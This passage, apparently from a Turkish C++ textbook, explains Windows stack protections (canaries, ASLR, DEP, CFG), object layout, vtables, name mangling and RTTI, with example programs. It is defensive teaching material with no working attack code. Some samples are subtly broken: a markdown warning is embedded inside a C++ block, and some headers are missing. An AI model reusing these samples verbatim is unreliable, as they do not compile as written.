    std::cout << "  " << std::setw(24) << "strcpy()" 
              << std::setw(24) << "strcpy_s() / strncpy_s()" << std::endl;
    std::cout << "  " << std::setw(24) << "strcat()" 
              << std::setw(24) << "strcat_s() / strncat_s()" << std::endl;
    std::cout << "  " << std::setw(24) << "sprintf()" 
              << std::setw(24) << "sprintf_s() / snprintf()" << std::endl;
    std::cout << "  " << std::setw(24) << "scanf(\"%s\")" 
              << std::setw(24) << "scanf_s() / fgets()" << std::endl;
    std::cout << "  " << std::setw(24) << "gets()" 
              << std::setw(24) << "fgets() (gets C11'de kaldırıldı!)" << std::endl;
    std::cout << "  " << std::setw(24) << "memcpy() (sınırsız)" 
              << std::setw(24) << "memcpy_s() / std::copy_n()" << std::endl;
    
    std::cout << "\n  [+] Modern C++: std::string, std::vector, std::array kullanin!" 
              << std::endl;
    std::cout << "  [+] MSVC /GS flag'i stack canary aktif eder (varsayilan ACIK)" 
              << std::endl;
    
    return 0;
}
```

---

## 4.5 — Savunma Mekanizmaları

### 🔬 Teknik Derinlik

#### 4.5.1 — Stack Canary (/GS)

```
Stack canary aktifken frame yapısı:

┌────────────────────┐
│  Return Address    │
├────────────────────┤
│  Saved RBP         │
├────────────────────┤
│  ★ Stack Cookie ★  │  ← Rastgele değer (her process başlangıcında üretilir)
├────────────────────┤
│  buffer[24-31]     │
│  buffer[16-23]     │
│  buffer[8-15]      │
│  buffer[0-7]       │
└────────────────────┘

Epilogue'da:
  1. Cookie'nin değişmediğini kontrol et
  2. Eğer değiştiyse → __security_check_cookie çağır → terminated!
```

```cpp
// MSVC'de stack cookie mekanizması:
// __security_cookie: ntdll tarafından process başlangıcında üretilen
//                    rastgele bir 64-bit değer

// Prologue'a eklenen kod:
//   mov  rax, qword ptr [__security_cookie]
//   xor  rax, rsp                          ; Cookie'yi RSP ile XOR'la
//   mov  qword ptr [rbp-8], rax            ; Stack'e yaz

// Epilogue'a eklenen kod:
//   mov  rcx, qword ptr [rbp-8]            ; Stack'teki cookie'yi oku
//   xor  rcx, rsp                          ; XOR'u geri al
//   call __security_check_cookie           ; Orijinal cookie ile karşılaştır
//   ; Farklıysa → STATUS_STACK_BUFFER_OVERRUN → process termination
```

#### 4.5.2 — ASLR (Address Space Layout Randomization)

```
ASLR kapalı (deterministik):          ASLR açık (rastgele):
  EXE: 0x140000000 (HER SEFERDE)       EXE: 0x7FF6A3B40000 (rastgele)
  DLL: 0x7FF812340000 (HER SEFERDE)    DLL: 0x7FFB99230000 (rastgele)
  Stack: 0x00000090F000 (HER SEFERDE)  Stack: 0x0000008BF000 (rastgele)
  Heap: 0x000001A00000 (HER SEFERDE)   Heap: 0x000002340000 (rastgele)

→ Saldırgan adresleri tahmin edemez!
```

PE header'daki `IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE` (0x0040) bayrak ASLR'yi aktifler.

#### 4.5.3 — DEP/NX (Data Execution Prevention)

```
DEP kapalı:                           DEP açık:
  Stack: READ + WRITE + EXECUTE        Stack: READ + WRITE (EXECUTE YOK!)
  Heap:  READ + WRITE + EXECUTE        Heap:  READ + WRITE (EXECUTE YOK!)
  
  → Saldırgan stack'e shellcode         → Saldırgan stack'e yazabilir ama
    yazıp çalıştırabilir                  çalıştıramaz → crash!
```

PE header'daki `IMAGE_DLLCHARACTERISTICS_NX_COMPAT` (0x0100) bayrak DEP'i aktifler.

#### 4.5.4 — CFG (Control Flow Guard)

```
CFG olmadan:                          CFG ile:
  call [rax]                           __guard_check_icall(rax)
  → rax herhangi bir adres olabilir    → rax geçerli fonksiyon tablosunda mı?
  → ROP/JOP saldırıları mümkün         → Tablosda yoksa → process terminated!
```

### 📌 Mini Örnek: Güvenlik Bayraklarını Kontrol Etme

```cpp
// security_check.cpp
// Derleme: cl /EHsc /W4 /std:c++17 security_check.cpp

#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <string>
#include <cstdint>

struct SecurityFlags {
    bool aslr;
    bool dep;
    bool cfg;
    bool highEntropyASLR;
    bool noSEH;
    bool stackCookie;  // /GS
};

SecurityFlags CheckPESecurity(const char* filePath) {
    SecurityFlags flags = {};
    
    HANDLE hFile = CreateFileA(filePath, GENERIC_READ, FILE_SHARE_READ,
                                nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) return flags;
    
    HANDLE hMap = CreateFileMappingA(hFile, nullptr, PAGE_READONLY, 0, 0, nullptr);
    if (!hMap) { CloseHandle(hFile); return flags; }
    
    auto* base = static_cast<uint8_t*>(MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0));
    if (!base) { CloseHandle(hMap); CloseHandle(hFile); return flags; }
    
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) goto cleanup;
    
    {
        auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
        if (nt->Signature != IMAGE_NT_SIGNATURE) goto cleanup;
        
        WORD dllCh = nt->OptionalHeader.DllCharacteristics;
        
        flags.aslr           = (dllCh & IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE) != 0;
        flags.dep            = (dllCh & IMAGE_DLLCHARACTERISTICS_NX_COMPAT) != 0;
        flags.cfg            = (dllCh & IMAGE_DLLCHARACTERISTICS_GUARD_CF) != 0;
        flags.highEntropyASLR = (dllCh & IMAGE_DLLCHARACTERISTICS_HIGH_ENTROPY_VA) != 0;
        flags.noSEH          = (dllCh & IMAGE_DLLCHARACTERISTICS_NO_SEH) != 0;
        
        // Stack cookie (/GS) PE header'dan anlaşılmaz — Load Config'e bakmak lazım
        auto& loadCfg = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
        flags.stackCookie = (loadCfg.VirtualAddress != 0 && loadCfg.Size > 0);
    }
    
cleanup:
    UnmapViewOfFile(base);
    CloseHandle(hMap);
    CloseHandle(hFile);
    return flags;
}

void PrintSecurity(const char* name, const SecurityFlags& f) {
    auto status = [](bool b) { return b ? "[ACIK] ✓" : "[KAPALI] ✗"; };
    
    std::cout << "\n  === " << name << " ===" << std::endl;
    std::cout << "    ASLR              : " << status(f.aslr) << std::endl;
    std::cout << "    High-Entropy ASLR : " << status(f.highEntropyASLR) << std::endl;
    std::cout << "    DEP/NX            : " << status(f.dep) << std::endl;
    std::cout << "    CFG               : " << status(f.cfg) << std::endl;
    std::cout << "    No SEH            : " << status(f.noSEH) << std::endl;
    std::cout << "    Load Config (GS)  : " << status(f.stackCookie) << std::endl;
    
    // Güvenlik skoru
    int score = f.aslr + f.dep + f.cfg + f.highEntropyASLR + f.noSEH + f.stackCookie;
    std::cout << "    Skor              : " << score << "/6";
    if (score >= 5) std::cout << " — Guclu ✓";
    else if (score >= 3) std::cout << " — Orta ⚠";
    else std::cout << " — Zayif ✗";
    std::cout << std::endl;
}

int main(int argc, char* argv[]) {
    std::cout << "=== PE Guvenlik Bayrak Kontrolcu ===" << std::endl;
    
    // Argüman verilmediyse sistem dosyalarını kontrol et
    if (argc > 1) {
        auto flags = CheckPESecurity(argv[1]);
        PrintSecurity(argv[1], flags);
    } else {
        const char* targets[] = {
            "C:\\Windows\\System32\\notepad.exe",
            "C:\\Windows\\System32\\cmd.exe",
            "C:\\Windows\\System32\\kernel32.dll",
            "C:\\Windows\\System32\\ntdll.dll",
        };
        for (auto* t : targets) {
            auto flags = CheckPESecurity(t);
            PrintSecurity(t, flags);
        }
    }
    
    return 0;
}
```

---

## 4.6 — Bölüm Özet Tablosu

| Kavram | Anahtar Bilgi |
|--------|---------------|
| Stack büyüme yönü | Aşağı doğru (yüksek → düşük adres) |
| RSP hizalama | Her zaman 16-byte hizalı olmalı (Win64) |
| Shadow space | 32 byte, her fonksiyon çağrısında zorunlu (Win64) |
| İlk 4 parametre | RCX, RDX, R8, R9 (Win64) |
| Dönüş değeri | RAX (integer), XMM0 (float) |
| Stack canary (/GS) | Return address'ten önce rastgele cookie |
| ASLR | Her yükleme farklı adres → tahmin engellenir |
| DEP/NX | Stack/Heap çalıştırılamaz → shellcode engellenir |
| CFG | Dolaylı çağrılar doğrulanır → ROP/JOP zorlaşır |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Call Stack Tracer" (Temel)
Bir program yaz ki 5 seviye derin fonksiyon çağrısı yapsın. Her seviyede RSP, RBP adreslerini ve return address'i yazsın. Stack'in her seviyede nasıl büyüdüğünü göster.

### Ödev 2: "Stack Overflow Detector" (Orta)
Recursive Fibonacci fonksiyonu yaz. Her çağrıda kalan stack alanını hesapla (`TEB` + `StackBase/StackLimit` kullanarak). Stack overflow'dan önce uyarı ver ve dur.

### Ödev 3: "Calling Convention Comparator" (İleri)
Aynı fonksiyonu `__cdecl`, `__stdcall`, `__fastcall` ve varsayılan (x64) convention'lar ile derle (`/FA`). Assembly çıktılarını karşılaştıran bir rapor yaz:
- Parametre geçiş farkları
- Stack temizleme farkları
- Üretilen toplam talimat sayısı

---

*Sonraki Bölüm: **Bölüm 5 — C++ Nesne Modeli: vtable, Object Layout, Name Mangling ve ABI***


# BÖLÜM 5: C++ Nesne Modeli — vtable, Object Layout, Name Mangling ve ABI

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"C++ nesneleri bellekte sadece veri değildir — hidden pointer'lar, padding byte'ları, vtable'lar barındırır. Bir nesnenin sizeof'u ile gerçek bellek yapısı arasındaki farkı bilmezsen, ne exploit yazabilirsin ne de performans optimize edebilirsin."*

---

## 5.0 — Bu Bölümde Ne Öğreneceksin?

- C++ nesnesinin bellekteki **fiziksel düzenini** (object layout)
- **Padding** ve **alignment** kurallarını ve neden boş byte'lar oluştuğunu
- **vtable/vptr** mekanizmasını: virtual fonksiyon çağrısı nasıl çalışır
- **Name mangling**: derleyicinin fonksiyon isimlerini nasıl dönüştürdüğünü
- **RTTI** (runtime type information) ve `dynamic_cast`'in iç yapısını
- **ABI** (Application Binary Interface) kavramını
- Tüm kavramları gösteren çalışan C++ projeleri

---

## 5.1 — Nesne Bellek Düzeni (Object Layout)

### 🏘️ Köylü Mantığı

Bir dolaba eşya yerleştiriyorsun. Çorapları bir rafa, gömlekleri bir rafa, pantolon askıya. Ama raflar arasında boşluk var — her raf 30 cm yüksekliğinde, 15 cm'lik çorap rafının yanında 15 cm boş kalıyor.

C++ nesnelerinde de aynı şey olur: CPU bazı veri tiplerinin belirli adreslere hizalanmış olmasını ister. Bu yüzden üyeler arasına **padding** (boşluk) byte'ları eklenir.

### 🔬 Teknik Derinlik

#### 5.1.1 — Temel Hizalama Kuralları

Her veri tipinin bir **alignment requirement** (hizalama gereksinimi) vardır:

```
Tip          Boyut     Hizalama    Açıklama
─────────    ──────    ────────    ──────────────────────
char         1 byte    1 byte     Her adreste olabilir
short        2 byte    2 byte     Çift adreste olmalı (0, 2, 4, 6...)
int          4 byte    4 byte     4'ün katı adreste (0, 4, 8, 12...)
long long    8 byte    8 byte     8'in katı adreste
float        4 byte    4 byte     4'ün katı
double       8 byte    8 byte     8'in katı
pointer      8 byte    8 byte     8'in katı (x64)
```

**Kural:** Bir struct'ın alignment'ı, en büyük üyesinin alignment'ına eşittir. Struct'ın toplam boyutu, bu alignment'ın katı olmalıdır (tail padding).

#### 5.1.2 — Padding Analizi

```cpp
// KÖTÜ düzen — 24 byte (8 byte boşa gider)
struct Bad {
    char  a;    // offset 0, 1 byte
                // 7 byte PADDING (b'nin 8-byte hizası için)
    double b;   // offset 8, 8 byte
    char  c;    // offset 16, 1 byte
                // 3 byte PADDING (d'nin 4-byte hizası için)
    int   d;    // offset 20, 4 byte
};              // sizeof = 24, ama gerçek veri = 14 byte → %42 israf!

// Bellek düzeni:
// Offset: 00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F 10 11 12 13 14 15 16 17
//         [a][P][P][P][P][P][P][P][b ─────────────────────][c][P][P][P][d ─────────]
//          P = padding byte

// İYİ düzen — 16 byte (sıralama değiştirildi)
struct Good {
    double b;   // offset 0, 8 byte
    int    d;   // offset 8, 4 byte
    char   a;   // offset 12, 1 byte
    char   c;   // offset 13, 1 byte
                // 2 byte PADDING (struct alignment = 8'in katı → 16)
};              // sizeof = 16, gerçek veri = 14 byte → %12.5 israf
```

### 📌 Mini Örnek: Object Layout Inspector

```cpp
// object_layout.cpp
// Derleme: cl /EHsc /W4 /std:c++17 object_layout.cpp

#include <iostream>
#include <iomanip>
#include <cstdint>
#include <cstddef>
#include <cstring>

// Bir struct üyesinin offset'ini, boyutunu ve padding'ini göster
#define SHOW_MEMBER(type, member) \
    std::cout << "    [+" << std::setw(3) << offsetof(type, member) \
              << "] " << std::setw(12) << std::left << #member \
              << std::right << " (" << sizeof(((type*)0)->member) << " byte)" \
              << std::endl;

#define SHOW_LAYOUT(type) \
    std::cout << "\n  " << #type << " — sizeof=" << sizeof(type) \
              << ", alignof=" << alignof(type) << std::endl;

// ── Test yapıları ──

struct PaddingDemo {
    char    a;      // 1 byte
    int     b;      // 4 byte — 4-byte hizalı → 3 byte padding sonrası
    char    c;      // 1 byte
    double  d;      // 8 byte — 8-byte hizalı → 7 byte padding sonrası
    short   e;      // 2 byte
};

struct OptimizedDemo {
    double  d;      // 8 byte (en büyük → başa)
    int     b;      // 4 byte
    short   e;      // 2 byte
    char    a;      // 1 byte
    char    c;      // 1 byte → toplam: 8+4+2+1+1 = 16, padding yok!
};

struct Empty {};    // sizeof = 1 (C++ standardı: her nesne benzersiz adres almalı)

struct BitFields {
    uint32_t isActive : 1;    // 1 bit
    uint32_t priority : 4;    // 4 bit
    uint32_t category : 8;    // 8 bit
    uint32_t reserved : 19;   // 19 bit
};  // sizeof = 4 byte (32 bit = 1 uint32_t'ye sığdı)

#pragma pack(push, 1)    // Padding'i devre dışı bırak
struct Packed {
    char    a;
    int     b;
    char    c;
    double  d;
    short   e;
};
#pragma pack(pop)

// Nesnenin ham byte'larını göster
template<typename T>
void DumpBytes(const char* label, const T& obj) {
    auto* bytes = reinterpret_cast<const uint8_t*>(&obj);
    std::cout << "  " << label << " (" << sizeof(T) << " byte): ";
    for (size_t i = 0; i < sizeof(T); i++) {
        if (i > 0 && i % 8 == 0) std::cout << " ";
        std::cout << std::hex << std::setfill('0') << std::setw(2) 
                  << static_cast<int>(bytes[i]);
    }
    std::cout << std::dec << std::setfill(' ') << std::endl;
}

int main() {
    std::cout << "=== C++ Object Layout Inspector ===" << std::endl;
    
    // ── Padding analizi ──
    SHOW_LAYOUT(PaddingDemo);
    SHOW_MEMBER(PaddingDemo, a);
    SHOW_MEMBER(PaddingDemo, b);
    SHOW_MEMBER(PaddingDemo, c);
    SHOW_MEMBER(PaddingDemo, d);
    SHOW_MEMBER(PaddingDemo, e);
    
    SHOW_LAYOUT(OptimizedDemo);
    SHOW_MEMBER(OptimizedDemo, d);
    SHOW_MEMBER(OptimizedDemo, b);
    SHOW_MEMBER(OptimizedDemo, e);
    SHOW_MEMBER(OptimizedDemo, a);
    SHOW_MEMBER(OptimizedDemo, c);
    
    std::cout << "\n  Kazanc: " << sizeof(PaddingDemo) << " → " 
              << sizeof(OptimizedDemo) << " byte ("
              << (sizeof(PaddingDemo) - sizeof(OptimizedDemo)) 
              << " byte tasarruf)" << std::endl;
    
    // ── Special cases ──
    SHOW_LAYOUT(Empty);
    std::cout << "    Bos struct = 1 byte (benzersiz adres icin)" << std::endl;
    
    SHOW_LAYOUT(BitFields);
    BitFields bf = {1, 5, 200, 0};
    DumpBytes("BitFields", bf);
    std::cout << "    isActive=" << bf.isActive << " priority=" << bf.priority 
              << " category=" << bf.category << std::endl;
    
    SHOW_LAYOUT(Packed);
    std::cout << "    #pragma pack(1): padding YOK — performans KOTU!" << std::endl;
    std::cout << "    Hizasiz erisim: x86'da yavas, ARM'da CRASH!" << std::endl;

> [!CAUTION] **UB Tehlikesi: Strict Aliasing ve Unaligned Access**
> `#pragma pack(1)` ile hizalanmamış üyelere pointer ile erişmek bazı platformlarda UB'dir. `reinterpret_cast<int*>` ile farklı tipteki belleğe erişmek **strict aliasing** ihlalidir — derleyici optimizasyonları bozulur. Güvenli alternatif: `std::memcpy` kullanın.
    
    // ── Byte dump karşılaştırma ──
    std::cout << "\n-- Byte Dump Karsilastirma --" << std::endl;
    PaddingDemo pd = {'A', 0x42424242, 'B', 3.14, 0x1234};
    OptimizedDemo od = {3.14, 0x42424242, 0x1234, 'A', 'B'};
    DumpBytes("PaddingDemo  ", pd);
    DumpBytes("OptimizedDemo", od);
    
    return 0;
}
```

---

## 5.2 — Virtual Fonksiyonlar ve vtable Mekanizması

### 🏘️ Köylü Mantığı

Bir restoranın menüsü var. "Yemek getir" dediğinde garson menüye bakıp hangi yemeği getireceğine karar veriyor. Farklı restoranlarda (alt sınıflar) menü farklı olabilir — ama "yemek getir" komutu aynı.

**vtable** bu menüdür. Her sınıfın bir menüsü (fonksiyon adresleri tablosu) vardır. **vptr** ise masanızdaki menü kartıdır — hangi restoranın menüsüne bakacağınızı söyler.

### 🔬 Teknik Derinlik

#### 5.2.1 — vtable/vptr Mekanizması

```cpp
class Animal {
public:
    virtual void Speak() { std::cout << "..."; }
    virtual void Move()  { std::cout << "move"; }
    virtual ~Animal() {}
    int age = 0;
};

class Dog : public Animal {
public:
    void Speak() override { std::cout << "Hav!"; }
    void Move() override  { std::cout << "kosu"; }
    int barkVolume = 10;
};
```

```
Bellek düzeni (x64, MSVC):

Animal nesnesi:                     Dog nesnesi:
┌────────────────────┐              ┌────────────────────┐
│ vptr (8 byte)      │ → vtable    │ vptr (8 byte)      │ → Dog vtable
├────────────────────┤              ├────────────────────┤
│ age (4 byte)       │              │ age (4 byte)       │ (Animal'dan miras)
│ padding (4 byte)   │              │ padding (4 byte)   │
└────────────────────┘              ├────────────────────┤
sizeof(Animal) = 16                 │ barkVolume (4 byte)│ (Dog'a özgü)
                                    │ padding (4 byte)   │
                                    └────────────────────┘
                                    sizeof(Dog) = 24

Animal vtable (statik, .rdata section'da):     Dog vtable:
┌─────────────────────────────────────┐        ┌─────────────────────────────────┐
│ [0] → Animal::Speak()              │        │ [0] → Dog::Speak()  (override) │
│ [1] → Animal::Move()               │        │ [1] → Dog::Move()   (override) │
│ [2] → Animal::~Animal()            │        │ [2] → Dog::~Dog()   (override) │
│ [3] → Animal::~Animal() (deleting) │        │ [3] → Dog::~Dog()   (deleting) │
└─────────────────────────────────────┘        └─────────────────────────────────┘
```

**Virtual fonksiyon çağrısı nasıl çalışır:**

```cpp
Animal* ptr = new Dog();
ptr->Speak();  // Hangi Speak çağrılır?
```

```nasm
; Derleyici ürettiği kod (kavramsal):
mov  rax, [rcx]           ; 1. vptr'yi oku: RAX = nesnenin ilk 8 byte'ı = vtable adresi
call qword [rax + 0]      ; 2. vtable[0]'ı çağır = Speak()
                           ;    Dog nesnesi ise → Dog::Speak() adresi
                           ;    Animal nesnesi ise → Animal::Speak() adresi
```

**Bu neden 2 bellek erişimi gerektirir?**
1. Nesne → vptr (nesnenin başındaki pointer'ı oku)
2. vptr → vtable[index] (vtable'daki fonksiyon adresini oku)

Bu "çift indirection" yüzünden virtual çağrı, normal çağrıdan ~2-5 cycle daha yavaştır. Ama asıl maliyet **branch misprediction**'dır — CPU, hangi fonksiyonun çağrılacağını önceden tahmin edemez.

#### 5.2.2 — vptr Nerede Konumlanır?

```
MSVC düzeni (vptr en başta):        GCC/Clang düzeni (genellikle aynı):
Offset 0: vptr (8 byte)            Offset 0: vptr (8 byte)
Offset 8: ilk üye                  Offset 8: ilk üye

Bu STANDARTTA TANIMLANMAMIŞTIR — compiler-specific!
Ama pratikte tüm büyük derleyiciler vptr'yi başa koyar.
```

### 📌 Mini Örnek: vtable Explorer

```cpp
// vtable_explorer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 /Od vtable_explorer.cpp
//   (/Od = optimizasyon kapalı — sanal çağrılar korunsun)

#include <iostream>
#include <iomanip>
#include <cstdint>
#include <cstring>
#include <typeinfo>

class Base {
public:
    virtual void FuncA() { std::cout << "    Base::FuncA" << std::endl; }
    virtual void FuncB() { std::cout << "    Base::FuncB" << std::endl; }
    virtual void FuncC() { std::cout << "    Base::FuncC" << std::endl; }
    virtual ~Base() = default;
    
    int baseData = 0xBBBB;
};

class Derived : public Base {
public:
    void FuncA() override { std::cout << "    Derived::FuncA" << std::endl; }
    // FuncB override edilmedi → Base::FuncB kalır
    void FuncC() override { std::cout << "    Derived::FuncC" << std::endl; }
    
    int derivedData = 0xDDDD;
};

// vtable'ı oku ve fonksiyon adreslerini göster
void ExploreVTable(const char* name, Base* obj) {
    std::cout << "\n  === " << name << " ===" << std::endl;
    std::cout << "    Nesne adresi  : 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(obj) << std::endl;
    std::cout << "    sizeof        : " << std::dec << sizeof(*obj) << " byte" << std::endl;
    std::cout << "    typeid        : " << typeid(*obj).name() << std::endl;
    
    // vptr = nesnenin ilk 8 byte'ı
    uintptr_t vptr;
    std::memcpy(&vptr, obj, sizeof(uintptr_t));
    std::cout << "    vptr          : 0x" << std::hex << vptr << std::endl;
    
    // vtable girişlerini oku (her giriş bir fonksiyon pointer'ı = 8 byte)
    auto* vtable = reinterpret_cast<uintptr_t*>(vptr);
    
    std::cout << "    vtable icerigi:" << std::endl;
    for (int i = 0; i < 5; i++) { // İlk 5 giriş (4 virtual func + deleting dtor)
        std::cout << "      [" << i << "] 0x" << std::hex << vtable[i] << std::endl;
    }
    
    // Fonksiyonları vtable üzerinden çağır (sanal çağrı simülasyonu)
    std::cout << "\n    vtable uzerinden cagri:" << std::endl;
    
    // vtable[0] = FuncA
    using VFunc = void(*)(Base*);  // this pointer + virtual fonksiyon
    // MSVC'de __thiscall: this = RCX
    // Doğrudan vtable'dan çağırmak tehlikelidir ve UB'dir,
    // bu sadece eğitim amaçlıdır.
    
    // Güvenli yol: normal virtual çağrı
    std::cout << "    obj->FuncA(): "; obj->FuncA();
    std::cout << "    obj->FuncB(): "; obj->FuncB();
    std::cout << "    obj->FuncC(): "; obj->FuncC();
    
    std::cout << std::dec;
}

// İki nesnenin vtable pointer'larını karşılaştır
void CompareVTables(Base* a, Base* b) {
    uintptr_t vptrA, vptrB;
    std::memcpy(&vptrA, a, sizeof(uintptr_t));
    std::memcpy(&vptrB, b, sizeof(uintptr_t));
    
    std::cout << "\n  --- vtable Karsilastirma ---" << std::endl;
    std::cout << "    Nesne A vptr: 0x" << std::hex << vptrA << std::endl;
    std::cout << "    Nesne B vptr: 0x" << vptrB << std::endl;
    std::cout << "    Ayni sinif mi: " << (vptrA == vptrB ? "EVET" : "HAYIR") 
              << std::dec << std::endl;
}

int main() {
    std::cout << "=== vtable Explorer ===" << std::endl;
    
    Base baseObj;
    Derived derivedObj;
    
    ExploreVTable("Base nesnesi", &baseObj);
    ExploreVTable("Derived nesnesi (Base* ile)", &derivedObj);
    
    // Aynı sınıftan iki nesne aynı vtable'ı paylaşır
    Base base2;
    CompareVTables(&baseObj, &base2);       // AYNI (ikisi de Base)
    CompareVTables(&baseObj, &derivedObj);    // FARKLI (Base vs Derived)
    
    // vtable'ın .rdata'da olduğunu göster
    uintptr_t vptr;
    std::memcpy(&vptr, &baseObj, sizeof(uintptr_t));
    
    MEMORY_BASIC_INFORMATION mbi;
    VirtualQuery(reinterpret_cast<void*>(vptr), &mbi, sizeof(mbi));
    
    std::cout << "\n  --- vtable Bellek Bolge Bilgisi ---" << std::endl;
    std::cout << "    Bolge basi : 0x" << std::hex 
              << reinterpret_cast<uintptr_t>(mbi.BaseAddress) << std::endl;
    std::cout << "    Koruma     : 0x" << mbi.Protect;
    if (mbi.Protect == PAGE_READONLY) std::cout << " (READ ONLY → .rdata ✓)";
    else if (mbi.Protect == PAGE_READWRITE) std::cout << " (READ/WRITE → .data)";
    std::cout << std::dec << std::endl;
    
    // Güvenlik notu
    std::cout << "\n  [!] Guvenlik: vtable READONLY bellekte → degistirilemez" << std::endl;
    std::cout << "  [!] vtable hijack: VirtualProtect ile RW yapilip adres degistirilebilir" << std::endl;
    std::cout << "  [!] CFG bu saldiriyi engeller (Bolum 4)" << std::endl;
    
    // UB uyarısı
    std::cout << "\n  [CAUTION] vptr'yi memcpy ile degistirmek Undefined Behavior'dur!" << std::endl;
    std::cout << "  [CAUTION] vtable adresi degismis nesneye virtual cagri = UB" << std::endl;
    
    return 0;
}
```

---

## 5.3 — Name Mangling (İsim Şifreleme)

### 🏘️ Köylü Mantığı

Bir şirkette üç Ahmet var: Yazılım Ahmet, Muhasebe Ahmet, Güvenlik Ahmet. Hepsini "Ahmet" diye çağırırsan karışır. Bu yüzden tam isimleri kullanılır: "Ahmet_Yazılım_int_bool", "Ahmet_Muhasebe_double".

C++ derleyicisi de aynısını yapar: `print(int)` ve `print(double)` ikisi de "print" adında, ama linker'ın ayırt edebilmesi için isimleri "süslenir" (mangling).

### 🔬 Teknik Derinlik

```cpp
// C++ fonksiyon isimleri → mangled isimler (MSVC):

void foo();                          // → ?foo@@YAXXZ
int  bar(int);                       // → ?bar@@YAHH@Z
void baz(int, double);               // → ?baz@@YAXHN@Z
int  MyClass::method(int) const;     // → ?method@MyClass@@QEBAHH@Z

namespace Utils {
    void helper(const std::string&); // → ?helper@Utils@@YAXAEBV?$basic_string...
}
```

**MSVC mangling formatı:**

```
?<isim>@<namespace/class>@@<calling_conv><return_type><params>@Z

Calling conv:  Y = __cdecl, Q = __thiscall, A = __cdecl (member)
Tipler:        H = int, N = double, X = void, D = char, _K = __int64
Modifiers:     A = &, P = *, Q = const*, A = const&
               E = __ptr64 (x64)
               B = const
```

```cpp
// C linkage: mangling YAPILMAZ
extern "C" void MyFunction();  // → MyFunction (düz isim, dekor yok)

// Bu yüzden DLL export'larda genellikle extern "C" kullanılır:
extern "C" __declspec(dllexport) int MyExportedFunc(int x);
// Export tablosunda düz "MyExportedFunc" olarak görünür
// Mangled: ?MyExportedFunc@@YAHH@Z — bu PE'de çirkin görünür
```

### 📌 Mini Örnek: Name Demangler

```cpp
// demangler.cpp
// Derleme: cl /EHsc /W4 /std:c++17 demangler.cpp Dbghelp.lib

#include <Windows.h>
#include <DbgHelp.h>
#include <iostream>
#include <string>
#include <vector>

#pragma comment(lib, "Dbghelp.lib")

// MSVC mangled ismi demangle et
std::string Demangle(const char* mangledName) {
    char buffer[1024];
    DWORD result = UnDecorateSymbolName(
        mangledName, buffer, sizeof(buffer),
        UNDNAME_COMPLETE    // Tam dekorasyon kaldırma
    );
    return result > 0 ? std::string(buffer) : std::string(mangledName);
}

// Test fonksiyonları (mangled isimlerini görmek için)
namespace Security {
    class Scanner {
    public:
        virtual bool Scan(const char* target, int depth) const { return true; }
        static int GetVersion() { return 1; }
    };
}

template<typename T>
T ProcessData(const T& input, size_t count) { return input; }

int main() {
    std::cout << "=== C++ Name Demangler ===" << std::endl;
    
    // Yaygın mangled isimler ve açılımları
    std::vector<std::pair<std::string, std::string>> names = {
        {"?foo@@YAXXZ",                          "void foo()"},
        {"?bar@@YAHH@Z",                         "int bar(int)"},
        {"?baz@@YAXHN@Z",                        "void baz(int, double)"},
        {"?method@MyClass@@QEAAHH@Z",            "int MyClass::method(int)"},
        {"?method@MyClass@@QEBAHH@Z",            "int MyClass::method(int) const"},
        {"?Scan@Scanner@Security@@UEBA_NPEBDH@Z", "Security::Scanner::Scan"},
        {"?GetVersion@Scanner@Security@@SAHXZ",   "Security::Scanner::GetVersion"},
        {"??0Scanner@Security@@QEAA@XZ",          "Security::Scanner::Scanner()"},
        {"??1Scanner@Security@@UEAA@XZ",          "Security::Scanner::~Scanner()"},
        {"??4MyClass@@QEAAAEAV0@AEBV0@@Z",        "MyClass::operator=(const MyClass&)"},
    };
    
    std::cout << "\n  Mangled → Demangled:" << std::endl;
    for (auto& [mangled, expected] : names) {
        std::string demangled = Demangle(mangled.c_str());
        std::cout << "    " << std::left << std::setw(48) << mangled 
                  << " → " << demangled << std::endl;
    }
    
    // ── Gerçek fonksiyon adreslerinden sembol bulma ──
    std::cout << "\n-- Gercek Fonksiyon Adresleri --" << std::endl;
    
    // PE export tablosundan (ntdll örneği)
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll) {
        // ntdll C fonksiyonları export eder → mangling yok
        auto* pAddr = GetProcAddress(hNtdll, "NtCreateFile");
        if (pAddr) {
            std::cout << "    NtCreateFile: 0x" << std::hex 
                      << reinterpret_cast<uintptr_t>(pAddr) << std::dec
                      << " (C linkage — mangling yok)" << std::endl;
        }
    }
    
    // extern "C" vs C++ karşılaştırma
    std::cout << "\n-- extern \"C\" Etkisi --" << std::endl;
    std::cout << "    C++ fonksiyonu: isim dekorasyon EKLENIR" << std::endl;
    std::cout << "    extern \"C\"    : isim OLDUĞU GİBİ kalir" << std::endl;
    std::cout << "    DLL export   : genellikle extern \"C\" kullanilir" << std::endl;
    std::cout << "    GetProcAddress(\"Func\"): MANGLED isimle CALISMAZ!" << std::endl;
    
    return 0;
}
```

---

## 5.4 — RTTI (Runtime Type Information)

### 🔬 Teknik Derinlik

RTTI, `dynamic_cast` ve `typeid` operatörlerini destekleyen mekanizmadır. vtable'ın **negatif offset'inde** veya **platform-specific konumda** type information pointer'ı saklanır.

```
MSVC RTTI yapısı:

vtable[-1] → RTTICompleteObjectLocator
                    │
                    ├→ TypeDescriptor (sınıf ismi: ".?AVDog@@")
                    ├→ ClassHierarchyDescriptor
                    │       └→ BaseClassArray
                    │              ├→ BaseClassDescriptor (Dog)
                    │              └→ BaseClassDescriptor (Animal)
                    └→ offset bilgisi (multiple inheritance için)
```

```cpp
// RTTI kullanımı
Base* ptr = new Derived();

// typeid: çalışma zamanında gerçek tipi öğren
std::cout << typeid(*ptr).name();   // "class Derived" (MSVC)

